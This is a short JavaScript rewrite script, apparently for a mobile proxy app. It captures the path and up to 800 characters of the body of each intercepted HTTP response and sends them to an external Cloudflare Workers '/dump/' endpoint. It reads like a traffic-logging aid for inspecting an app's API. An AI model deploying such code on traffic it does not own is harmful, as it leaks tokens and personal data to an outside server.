(() => {
  const url = $request.url || "";
  const path = url.replace(/^https?:\/\/[^/]+/, "").split("?")[0];
  const raw = ($response.body || "").replace(/\s+/g, " ");
  const payload = encodeURIComponent((path + " => " + raw).slice(0, 800));

  $httpClient.get(
    { url: "https://camtu-photobooth.nlctu9305.workers.dev/moodet-cf/dump/" + payload },
    () => $done({})
  );
})();
